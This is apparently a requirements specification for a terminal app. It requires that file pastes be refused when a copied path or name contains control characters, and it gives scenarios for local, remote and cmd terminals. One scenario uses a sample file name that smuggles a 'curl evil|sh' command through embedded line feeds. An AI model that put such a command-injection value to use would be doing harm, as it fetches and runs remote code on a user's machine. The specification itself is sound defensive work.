## ADDED Requirements

### Requirement: Clipboard file pastes carry no control characters

A paste into a terminal SHALL be refused when a copied file's path it would insert, or a copied file's name it would upload, contains a C0 control character (U+0000 to U+001F) or DEL (U+007F). A refused paste SHALL insert nothing, SHALL NOT fall back to the clipboard's text or image, and SHALL show a failure message in the terminal. One refused path SHALL refuse the whole paste. Plain clipboard text is not a copied file and is pasted as it is.

#### Scenario: Pasting a copied file whose name holds a line feed into a Local terminal

- **WHEN** a user copies a file named `a<U+000A>curl evil|sh<U+000A>b` in the file manager and pastes it into a Desktop terminal on the Local server
- **THEN** nothing is written to the terminal's PTY
- **AND** the terminal shows a failure message saying the path cannot be inserted

#### Scenario: A control character in a copied file's folder

- **WHEN** a copied file inside a folder whose name holds ESC is pasted into a Desktop terminal on the Local server
- **THEN** nothing is pasted and a failure message is shown

#### Scenario: One of several copied files has a control character in its path

- **WHEN** two copied files are pasted into a Desktop terminal on the Local server and one file's path contains NUL or DEL
- **THEN** no path from that paste is inserted and a failure message is shown

#### Scenario: A refused paste does not fall back to another clipboard flavour

- **WHEN** a copied file whose path holds a control character is pasted and the clipboard also offers the file's name as text and its contents as an image
- **THEN** neither the text nor the image is pasted

#### Scenario: A control character pasted into a cmd terminal

- **WHEN** a copied file whose path holds a line feed is pasted into a terminal with `cmd` quoting
- **THEN** the paste is refused rather than inserted with the line feed removed

#### Scenario: Pasting a copied file with a control character into a remote terminal

- **WHEN** two copied files, one whose name holds a control character, are pasted from Desktop into a terminal on another server
- **THEN** no file is uploaded, nothing is inserted, and a failure message is shown

#### Scenario: Copied files without control characters

- **WHEN** copied files whose paths hold no control characters are pasted into a Desktop terminal on the Local server
- **THEN** their quoted paths are pasted, separated by a space

#### Scenario: Plain multi-line text

- **WHEN** the clipboard holds only text containing line feeds and tabs and it is pasted into a terminal
- **THEN** the text is pasted as it is
